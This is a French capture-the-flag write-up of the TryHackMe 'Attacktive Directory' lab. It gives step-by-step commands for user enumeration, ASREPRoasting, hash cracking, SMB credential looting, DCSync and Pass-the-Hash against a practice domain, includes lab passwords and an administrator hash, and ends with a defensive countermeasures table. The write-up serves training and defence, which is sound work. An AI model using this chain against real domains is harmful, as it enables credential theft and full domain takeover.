# Attacktive Directory — TryHackMe

> **Compromission complète d'un domaine Active Directory**, d'une simple adresse IP jusqu'au contrôle total du domaine.
> Difficulté : **Medium** · Thème : **Active Directory** · Auteur : **Faycel Zidi**

---

## Résumé

Depuis une simple adresse IP, sans aucun identifiant de départ, on prend le contrôle total du domaine `spookysec.local`.

**Chaîne d'attaque :** énumération → ASREPRoasting → cassage de hash → accès SMB → DCSync → Pass-the-Hash.

Chaque étape exploite une **mauvaise configuration**, pas une faille logicielle.

**Outils :** `nmap`, `enum4linux-ng`, `kerbrute`, `impacket` (GetNPUsers, secretsdump), `john`, `smbmap`, `smbclient`, `evil-winrm`.

---

## 1. Reconnaissance (nmap)

- **Le déclencheur :** je n'ai qu'une adresse IP. Première question : « à quoi ai-je affaire ? ».
- **Pourquoi :** nmap révèle les services ouverts ; voir les ports 88 / 389 / 445 ensemble = signature d'un contrôleur de domaine AD.
- **Résultat :** confirmation que c'est un domaine Active Directory → je vais jouer sur Kerberos (88) et SMB (445).

```bash
echo "10.112.154.196 spookysec.local" | sudo tee -a /etc/hosts
nmap -p53,80,88,135,139,389,445,464,593,636,3268,3269,3389 -A spookysec.local
```

---

## 2. Énumération SMB (enum4linux-ng)

- **Le déclencheur :** le port 445 (SMB) est ouvert ; SMB est souvent bavard → première source d'info gratuite.
- **Pourquoi :** récolter le maximum avant d'attaquer (nom de domaine, machine, utilisateurs).
- **Résultat :** j'obtiens le nom du domaine `THM-AD`, mais **pas** la liste des utilisateurs → je devrai passer par une autre méthode.

```bash
enum4linux-ng -A spookysec.local
```

![Énumération SMB](captures/02-enum4linux.png)

---

## 3. Énumération des utilisateurs (kerbrute)

- **Le déclencheur :** l'énumération SMB anonyme n'a pas donné d'utilisateurs ; or je ne peux rien attaquer sans noms.
- **Pourquoi :** `kerbrute` interroge Kerberos (port 88) pour valider des noms, sans tester de mot de passe (discret).
- **Résultat :** 16 utilisateurs valides. Par leur nom, `svc-admin` (compte de service) et `backup` (droits probables) attirent l'attention.

```bash
wget https://raw.githubusercontent.com/Sq00ky/attacktive-directory-tools/master/userlist.txt -O userlist.txt
kerbrute userenum --dc spookysec.local -d spookysec.local userlist.txt
```

![Énumération des utilisateurs](captures/03-kerbrute.png)

---

## 4. ASREPRoasting (GetNPUsers)

- **Le déclencheur :** j'ai des noms mais aucun mot de passe. Y a-t-il un compte sans pré-authentification Kerberos ?
- **Pourquoi :** un tel compte permet de récupérer un hash de mot de passe sans rien connaître au départ.
- **Résultat :** `svc-admin` est vulnérable → je récupère son hash AS-REP.

```bash
GetNPUsers.py spookysec.local/svc-admin -no-pass -dc-ip 10.112.154.196 | tee hash.txt
```

![ASREPRoasting](captures/04-asreproast.png)

---

## 5. Cassage du hash (John the Ripper)

- **Le déclencheur :** un hash n'est pas un mot de passe ; un hash Kerberos ne peut **pas** être « passé », il doit être cassé.
- **Pourquoi :** John teste des milliers de mots hors-ligne (aucune alerte côté cible) jusqu'à retrouver le bon.
- **Résultat :** mot de passe trouvé → `svc-admin : management2005`. Leçon : mot de passe trop faible.

```bash
wget https://raw.githubusercontent.com/Sq00ky/attacktive-directory-tools/master/passwordlist.txt -O passwordlist.txt
john --wordlist=passwordlist.txt hash.txt
```

![Cassage du hash](captures/05-john.png)

---

## 6. Accès SMB et compte backup

- **Le déclencheur :** nouveau compte (`svc-admin`) → je re-teste les partages, cette fois **authentifié**.
- **Pourquoi :** les partages contiennent souvent des fichiers sensibles oubliés par les admins.
- **Résultat :** un fichier d'identifiants (caché en Base64, **pas** chiffré) révèle le compte `backup : backup2517860`.

```bash
smbmap -H spookysec.local -u svc-admin -p management2005
smbclient //spookysec.local/backup -U svc-admin   # smb: \> get backup_credentials.txt
base64 -d backup_credentials.txt
```

![Partages SMB](captures/06a-smbmap.png)

![Décodage Base64](captures/06b-base64.png)

> **Note :** Base64 n'est **pas** du chiffrement, juste un encodage décodable par n'importe qui. Stocker un mot de passe en Base64 ne le protège pas.

---

## 7. Élévation de privilèges — DCSync (secretsdump)

- **Le déclencheur :** nouveau compte `backup` → quels droits spéciaux a-t-il ? Un compte « backup » a souvent le droit de réplication.
- **Pourquoi :** ce droit permet de se faire passer pour un contrôleur et de demander **tous** les hashes du domaine.
- **Résultat :** extraction du hash NT de l'Administrateur (et de tous les comptes).

```bash
secretsdump.py backup:backup2517860@spookysec.local -just-dc
```

![DCSync](captures/07-dcsync.png)

---

## 8. Accès final — Pass-the-Hash (evil-winrm)

- **Le déclencheur :** j'ai le hash NT de l'Administrateur, mais pas son mot de passe. Sous Windows, ce n'est pas un obstacle.
- **Pourquoi :** un hash NT suffit à s'authentifier (NTLM) ; le Pass-the-Hash marche **même si le mot de passe est incassable**.
- **Résultat :** session Administrateur du domaine → compromission complète + les 3 flags.

```bash
evil-winrm -i spookysec.local -u administrator -H 0e0363213e37b94221497260b0bcb4fc
```

![Session Administrateur](captures/08a-evilwinrm.png)

![Flags](captures/08b-flags.png)

---

## Le fil rouge de l'attaque

```
Reconnaissance (nmap)
 └─ Énumération SMB  →  domaine THM-AD
     └─ Énumération users (kerbrute)  →  svc-admin, backup
         └─ ASREPRoast  →  hash de svc-admin
             └─ Cassage (John)  →  management2005
                 └─ Partage SMB  →  compte backup (Base64)
                     └─ DCSync  →  hash NT de l'Administrateur
                         └─ Pass-the-Hash  →  Administrateur du domaine
```

Chaque étape **nourrit** la suivante. L'attaque ne repose sur aucune vulnérabilité logicielle, uniquement sur des **mauvaises configurations**.

---

## Côté défense (Blue Team)

| Faille exploitée | Contre-mesure |
|---|---|
| Pré-authentification Kerberos désactivée | Activer la pré-auth sur tous les comptes |
| Mot de passe de service faible | Mots de passe longs/aléatoires, comptes gMSA |
| Identifiants stockés dans un partage | Jamais de secrets en clair/Base64 sur un partage |
| Droit de réplication (DCSync) mal attribué | Restreindre la réplication aux seuls contrôleurs |
| Pass-the-Hash possible | Surveiller NTLM, appliquer le *tiering* administratif |

---

## Ce que j'ai appris

*(À compléter avec mes propres mots : ce qui m'a marqué, ce que j'ai compris sur Active Directory, ce qui m'a bloqué et comment je l'ai résolu.)*
